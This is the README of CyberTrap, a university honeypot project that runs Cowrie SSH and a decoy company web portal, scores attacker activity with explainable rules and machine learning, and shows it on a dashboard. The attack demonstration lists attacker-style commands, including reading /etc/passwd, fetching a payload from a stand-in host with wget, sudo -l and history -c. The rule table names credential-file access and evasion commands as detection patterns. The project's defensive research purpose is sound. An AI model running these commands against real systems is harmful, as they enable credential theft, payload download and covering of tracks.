<div align="center">

# 🛡️ CyberTrap

**An intelligent, explainable honeypot platform for SSH and HTTP attack research**

Deploys deceptive SSH and web honeypots in an isolated Docker lab, captures every attacker action,<br/>
scores the risk with explainable rules and machine learning, and shows it on a live SOC-style dashboard.

![Python](https://img.shields.io/badge/Python-3.11%2B-3776AB?logo=python&logoColor=white)
![Flask](https://img.shields.io/badge/Flask-3.1-000000?logo=flask&logoColor=white)
![React](https://img.shields.io/badge/React-19-61DAFB?logo=react&logoColor=black)
![TypeScript](https://img.shields.io/badge/TypeScript-5.9-3178C6?logo=typescript&logoColor=white)
![Vite](https://img.shields.io/badge/Vite-7-646CFF?logo=vite&logoColor=white)
![Tailwind CSS](https://img.shields.io/badge/Tailwind_CSS-4-06B6D4?logo=tailwindcss&logoColor=white)
![SQLite](https://img.shields.io/badge/SQLite-3-003B57?logo=sqlite&logoColor=white)
![Docker](https://img.shields.io/badge/Docker-isolated_lab-2496ED?logo=docker&logoColor=white)
![scikit-learn](https://img.shields.io/badge/scikit--learn-Isolation_Forest-F7931E?logo=scikitlearn&logoColor=white)
![Platform](https://img.shields.io/badge/Platform-Ubuntu_24.04-E95420?logo=ubuntu&logoColor=white)

[Features](#-features) ·
[Architecture](#-architecture) ·
[Quick start](#-quick-start) ·
[Attack demo](#-running-an-attack-demonstration) ·
[Risk scoring](#-explainable-risk-scoring) ·
[Security](#-security-model) ·
[Docs](#-documentation)

</div>

---

> [!WARNING]
> CyberTrap is a **university research and teaching project**. Deploy it only on networks and
> machines you own or are authorised to use. All credentials, documents and API keys inside the
> honeypots are **fictional decoys**. Never place real secrets in them.

## 📖 Overview

CyberTrap lures attackers into two convincing but fake services:

| Honeypot | Port | What the attacker sees |
|---|---:|---|
| **Cowrie SSH** | `2222` | A fake Linux shell with planted files such as `admin_passwords.txt`, `database_backup.sql` and `config.txt` |
| **HTTP portal** | `8080` | *Corvane Logistics*, a fictional company portal with a login page, a document library of decoy files and a monitored API endpoint |

Every login attempt, command, page request, document view and download is collected, de-duplicated
and stored in SQLite. Rule-based detection, deception tracking and an unsupervised ML model then
analyse it. An administrator watches it live on a private React dashboard. Each risk score shows
**which evidence caused it, how many points it added and how the score changed over time**.

## ✨ Features

### Deception
- **Cowrie SSH honeypot.** Custom accepted credentials and planted decoy files in `/root`.
- **Adaptive HTTP portal.** Fictional company branding, a login page, a document library and a
  deception level that rises with suspicious behaviour.
- **Decoy documents.** `database_backup.sql`, `customer_records.csv` and `confidential_report.pdf`,
  all with fake data only. Views and downloads are recorded separately.
- **Honeytoken HT-001.** A fake API key planted in decoy files. It fires `honeytoken.triggered` only
  when someone actually *uses* it against the monitored endpoint. The value is never logged.

### Detection and analysis
- **Explainable rule engine.** Failed and repeated logins, brute force, username enumeration,
  discovery, credential access, tool downloads, execution, defence evasion, privilege escalation,
  probing and decoy access.
- **Two levels of risk.** A *session* score for one connection, and an *observed-attacker* score
  per source IP across all of its sessions. Each rule counts once and scores are capped at 100.
- **Before-and-after risk history.** Every change stores the previous and new score, the triggering
  rule, the event, the session and a plain-language explanation.
- **Machine learning.** An Isolation Forest anomaly detector, always shown as a signal and never as
  a confirmed attack.
- **Attacker profiling.** Separates *observed*, *inferred* and *unavailable* information. Location
  is estimated with MaxMind GeoLite2 (optional, needs your own database).
- **Accurate attribution.** The ingress gateway logs each `client ↔ upstream` connection, so
  sessions keep the real client IP. Client-supplied headers such as `X-Forwarded-For` are never
  trusted.

### Dashboard (10 sections)
| | | |
|---|---|---|
| 01 · Dashboard | 02 · Live Monitoring | 03 · Attackers |
| 04 · Sessions (timeline and replay) | 05 · AI/ML Detection | 06 · Deception Events |
| 07 · Investigation Chatbot | 08 · Reports (PDF / CSV) | 09 · Lab Management |
| 10 · Settings and audit log | | |

- **Real-time updates** over Server-Sent Events, with a notification centre that has an unread
  badge, history, mark-as-read and an optional sound.
- **Investigation chatbot** that answers from the CyberTrap database only. It never makes up data.
- **Administrator authentication** with hashed passwords, HttpOnly sessions and an audit log.

### Operations
- **One-command lab setup** with isolation checks.
- **Live pipeline** with `start | status | logs | stop | restart`.
- **Safe demo reset.** Dry run, backup, typed confirmation and verification.
- **Full project backup** with checksums and restore steps.
- **Remote access modes.** *LAN* allows one approved laptop. *Public* is optional and lets internet
  users reach the honeypot ports only. It comes with a public-IP and CGNAT diagnostic.

## 🏗️ Architecture

```mermaid
flowchart LR
    A["🧑‍💻 Attacker<br/>(LAN laptop or internet)"] -->|"TCP 2222 / 8080 only"| GW["cybertrap_ingress<br/>gateway · rate limits<br/>connection log"]
    subgraph LAB["Docker network cybertrap_lab (internal, no internet)"]
        S["Cowrie SSH<br/>honeypot"]
        H["HTTP portal<br/>honeypot"]
    end
    GW --> S
    GW --> H
    S & H & GW -->|JSON logs| EX["export_logs.sh"]
    EX --> PL["live_pipeline.sh → run_pipeline.sh<br/>collect · de-duplicate · attribute<br/>rules · deception · ML · risk · notifications"]
    PL --> DB[("SQLite")]
    DB --> API["Flask API + SSE<br/>127.0.0.1:5000"]
    API --> UI["React dashboard<br/>127.0.0.1:5173"]
    ADM["👤 Administrator<br/>(Laptop 1 only)"] --> UI
```

| Layer | Technology |
|---|---|
| Honeypots | [Cowrie](https://github.com/cowrie/cowrie) (Docker), Flask HTTP portal (Docker), Python asyncio TCP gateway |
| Pipeline | Bash orchestration and Python collectors, rule engine, deception engine, correlation |
| Storage | SQLite with versioned, non-destructive migrations |
| Machine learning | scikit-learn Isolation Forest, pandas, NumPy |
| Backend | Flask 3, Server-Sent Events, Werkzeug password hashing, ReportLab (PDF) |
| Frontend | React 19, TypeScript, Vite 7, Tailwind CSS 4, TanStack Query, Recharts |
| Testing | Python `unittest`/pytest, Vitest, Testing Library, Playwright |

## 📁 Project structure

```
CyberTrap/
├── backend/              Flask API, auth, migrations, notifications, reset
│   ├── api/              query and intelligence endpoints
│   ├── collectors/       Cowrie, HTTP and ingress log importers
│   ├── detection/        rule engine, ML detector, risk config, attacker risk
│   ├── deception/        decoy/honeytoken catalogue and deception engine
│   ├── intelligence/     profiling, fingerprints, attack chains, GeoIP
│   ├── chatbot/          database-only investigation assistant
│   ├── reports/          dependency-free PDF writer
│   └── streaming/        Server-Sent Events stream
├── frontend/             React + TypeScript dashboard (Vite)
├── honeypot/
│   ├── cowrie/           userdb and planted decoy files (honeyfs)
│   ├── http_decoy/       Corvane portal: app, templates, decoy files, Dockerfile
│   ├── ingress/          TCP ingress gateway + Dockerfile
│   └── client/           simulated attacker profiles
├── ml/                   training script, training data, saved model
├── scripts/              lab setup, live pipeline, remote access, backup, reset
├── tests/                backend, pipeline, gateway and script tests
├── docs/                 architecture, database, API, security, demo guides
├── database/             SQLite database (created at runtime, not committed)
├── logs/                 exported honeypot logs (runtime)
└── run_pipeline.sh       one-shot analysis pipeline
```

## 🚀 Quick start

### Prerequisites

| Requirement | Version |
|---|---|
| OS | Ubuntu 24.04 LTS (other recent Linux distributions should work) |
| Docker Engine | 24+ |
| Python | 3.11+ |
| Node.js | 20.19+ or 22.12+ |

### 1. Install

```bash
git clone <your-repository-url> CyberTrap
cd CyberTrap

python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt

cd frontend && npm install && cd ..
chmod +x run_pipeline.sh scripts/*.sh
```

### 2. Build the lab and create an administrator

```bash
./scripts/lab_setup.sh                                  # isolated network + Cowrie + HTTP portal
python3 -m backend.migrations                           # create / upgrade the database schema
python3 -m backend.auth create-admin --username admin   # there are no default credentials
./scripts/cowrie_configure.sh                           # SSH demo logins + planted decoy files
```

### 3. Run

Open three terminals in the project folder:

```bash
# Terminal 1: backend API (private)
source venv/bin/activate && python3 -m backend.app      # → http://127.0.0.1:5000

# Terminal 2: dashboard (private, never add --host)
cd frontend && npm run dev                              # → http://127.0.0.1:5173

# Terminal 3: live collection and analysis
source venv/bin/activate && ./scripts/live_pipeline.sh start
./scripts/live_pipeline.sh status
```

Open **http://127.0.0.1:5173** and sign in with the administrator account you created.

> [!TIP]
> No attacker yet? Generate realistic lab traffic with `./scripts/simulate_attackers.sh --count 4`.

A detailed walkthrough with expected output and troubleshooting is in **[RUN_WEBSITE.md](RUN_WEBSITE.md)**.

## 🎯 Running an attack demonstration

Allow a second laptop on the same Wi-Fi (on the server):

```bash
./scripts/remote_access.sh enable --lan-ip <SERVER_LAN_IP> --client <ATTACKER_LAN_IP>
./scripts/check_remote_access.sh
```

From the attacker laptop:

```bash
# SSH honeypot: fake shell, nothing runs on the real server
ssh -p 2222 root@<SERVER_LAN_IP>                 # demo password: Corvane@2026
whoami; uname -a; cat /etc/passwd; cat admin_passwords.txt
wget http://example.invalid/test-payload; sudo -l; history -c

# HTTP honeypot
xdg-open http://<SERVER_LAN_IP>:8080             # demo account: j.harper@corvane.lab / Harbor#2026
curl -H "X-API-Key: CYBERTRAP-FAKE-KEY-001" \
     http://<SERVER_LAN_IP>:8080/api/v1/integrations/status   # honeytoken trigger
```

On the server, follow the risk updates live:

```text
$ ./scripts/live_pipeline.sh logs -f
[CYBERTRAP RISK UPDATE]
  Attacker:       <attacker IP>
  Session:        <session ID>
  Event:          honeytoken.triggered
  Rule:           honeytoken  (Used the planted fake API key (honeytoken).)
  Previous score: 30 (Medium)
  New score:      60 (+30)
  Risk level:     High
  !!! WARNING: <attacker IP> reached HIGH risk. Investigate in the dashboard (Attackers).
```

Disable remote access afterwards with `./scripts/remote_access.sh disable`. All demo credentials
are fictional and documented in [docs/DEMO_GUIDE.md](docs/DEMO_GUIDE.md).

## 📊 Explainable risk scoring

| Score | Level |
|---:|---|
| 0–20 | 🟢 Low |
| 21–40 | 🟡 Medium |
| 41–70 | 🟠 High |
| 71–100 | 🔴 Critical |

<details>
<summary><b>Rule weights (default configuration)</b></summary>

| SSH evidence | Points | HTTP evidence | Points |
|---|---:|---|---:|
| 1–2 failed logins | +5 | 1–2 failed portal logins | +5 |
| 3+ failed logins *(replaces +5)* | +15 | 3+ failed portal logins *(replaces +5)* | +15 |
| 5+ failed logins within 60 s *(replaces +15)* | +25 | Demo account login accepted | +10 |
| Username enumeration | +10 | Probe of sensitive paths (`/admin`, `/.env` …) | +10 |
| Successful decoy login | +10 | Fake admin console login | +10 |
| System discovery (2+ commands) | +10 | Decoy document viewed / downloaded | +20 |
| Credential access (`/etc/passwd`, `/etc/shadow` …) | +20 | 2+ different decoy documents | +10 |
| Tool download (`wget`, `curl`, `scp` …) | +20 | Deception level 3 reached | +5 |
| Execution / persistence | +20 | **Honeytoken used** | **+30** |
| Defence evasion (`history -c` …) | +20 | | |
| Privilege escalation (`sudo`, `su`) | +20 | **Attacker-level:** SSH **and** HTTP from one IP | +10 |
| Planted decoy file accessed | +20 | ML anomaly *(context only)* | — |

</details>

**Scoring principles**
- Each rule counts **once** per session, and once per attacker. Repeating an action never inflates the score.
- Failed-login tiers **replace** each other. They never stack as 5 + 15 + 25.
- Scores are capped at **100**. Every point is listed with its evidence on the dashboard.
- Weights and thresholds live in [`backend/detection/risk_config.py`](backend/detection/risk_config.py)
  and can be overridden with a JSON file (`CYBERTRAP_RISK_CONFIG`).

## 🔒 Security model

| Component | Exposure |
|---|---|
| Cowrie SSH `2222`, HTTP portal `8080` | Reachable **only** through the ingress gateway, published on the LAN IP; internet only in opt-in public mode |
| Dashboard `5173`, API `5000` | **Loopback only.** Vite refuses other hosts; the API rejects non-loopback clients |
| SQLite database, Docker, real SSH `22` | Never exposed |

- Honeypots run on an **internal** Docker network with no route to the internet or the host.
- The gateway forwards only to two fixed private upstreams, with per-client and total connection limits.
- Attacker commands run only inside Cowrie's emulated shell, never on the host.
- Honeypot passwords and honeytoken values are **never stored or logged**. Planted token values are
  masked (`[HT-001 redacted]`) in the dashboard, notifications, reports and terminal output.
- Administrator accounts use hashed passwords, HttpOnly and SameSite=Strict session cookies, and an audit log.
- Database migrations are additive. The demo reset makes a backup first and needs a typed confirmation.

See [docs/SECURITY.md](docs/SECURITY.md) and [docs/PUBLIC_ACCESS.md](docs/PUBLIC_ACCESS.md).

## 🧪 Testing

```bash
# Backend, pipeline, gateway and script tests
source venv/bin/activate
python3 -m unittest discover -s tests     # or, with pytest installed: python3 -m pytest tests

# Frontend: lint, unit tests, production build
cd frontend
npm run lint && npm run test && npm run build

# End-to-end tests (Playwright, mocked API)
npx playwright install chromium    # first time only
npm run test:e2e
```

The tests use temporary databases and a simulated Docker CLI, so they never touch the running lab.

## 🛠️ Useful commands

| Task | Command |
|---|---|
| Lab status and isolation check | `./scripts/lab_setup.sh --status` |
| Live pipeline control | `./scripts/live_pipeline.sh start \| status \| logs -f \| stop \| restart` |
| One-off analysis | `./run_pipeline.sh --export` |
| Database summary | `python3 scripts/db_status.py` |
| Remote access mode | `./scripts/remote_access.sh status` |
| Public IP / CGNAT diagnostic | `./scripts/remote_access.sh public-ip` |
| Full backup | `./scripts/backup_project.sh` |
| Safe demo reset | `./scripts/reset_demo_data.sh --dry-run` |
| Schema version | `python3 -m backend.migrations --status` |

## 📚 Documentation

| Document | Contents |
|---|---|
| [RUN_WEBSITE.md](RUN_WEBSITE.md) | Step-by-step setup, operation and troubleshooting |
| [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) | System design and data flow |
| [docs/DATABASE_DESIGN.md](docs/DATABASE_DESIGN.md) | Tables, migrations and relationships |
| [docs/API_DOCUMENTATION.md](docs/API_DOCUMENTATION.md) | REST and SSE endpoints |
| [docs/SECURITY.md](docs/SECURITY.md) | Security design and residual risks |
| [docs/REMOTE_LAB_SETUP.md](docs/REMOTE_LAB_SETUP.md) | Two-laptop LAN setup |
| [docs/PUBLIC_ACCESS.md](docs/PUBLIC_ACCESS.md) | Optional public mode, CGNAT and router forwarding |
| [docs/DEMO_GUIDE.md](docs/DEMO_GUIDE.md) | Live demonstration script |
| [docs/TESTING.md](docs/TESTING.md) | Test strategy and coverage |
| [UPDATE5_NOTES.md](UPDATE5_NOTES.md) | Latest release notes and rollback |

## 📸 Screenshots

<!--
Generate real screenshots from your running instance (backend + dashboard running, admin signed in):
    cd frontend && npm run screenshots        # writes docs/screenshots/*.png
then remove this comment block's markers to show them:

| Dashboard | Live Monitoring |
|---|---|
| ![Dashboard](docs/screenshots/01-dashboard.png) | ![Live Monitoring](docs/screenshots/02-live-monitoring.png) |
| **Attackers** | **Deception Events** |
| ![Attackers](docs/screenshots/03-attackers.png) | ![Deception](docs/screenshots/06-deception-events.png) |
-->

*Screenshots can be generated from a running instance with `cd frontend && npm run screenshots`.*

## ⚠️ Limitations

- Built and tested for a single Ubuntu host. It is not a production SIEM.
- Public reachability depends on your router, ISP (CGNAT) and network policy. Verify it from an external network.
- GeoIP needs your own MaxMind GeoLite2 databases in `database/geoip/`. Without them, locations are reported as unavailable.
- The ML model is an unsupervised anomaly signal. It is never treated as proof of an attack.
- A source IP is an observed network address, not a verified identity. NAT and VPNs can hide or share addresses.

## 🙏 Acknowledgements

- [Cowrie](https://github.com/cowrie/cowrie), the SSH/Telnet honeypot
- [MaxMind GeoLite2](https://dev.maxmind.com/geoip/geolite2-free-geolocation-data) for IP geolocation
- [scikit-learn](https://scikit-learn.org/), [Flask](https://flask.palletsprojects.com/), [React](https://react.dev/), [Vite](https://vite.dev/) and [Tailwind CSS](https://tailwindcss.com/)

## 📄 License

This project was developed for academic purposes. Add a `LICENSE` file (for example MIT) before
publishing if you want others to reuse the code. Cowrie and other third-party components keep
their own licenses.

<div align="center">
<sub>CyberTrap · Information Security university project · use responsibly</sub>
</div>
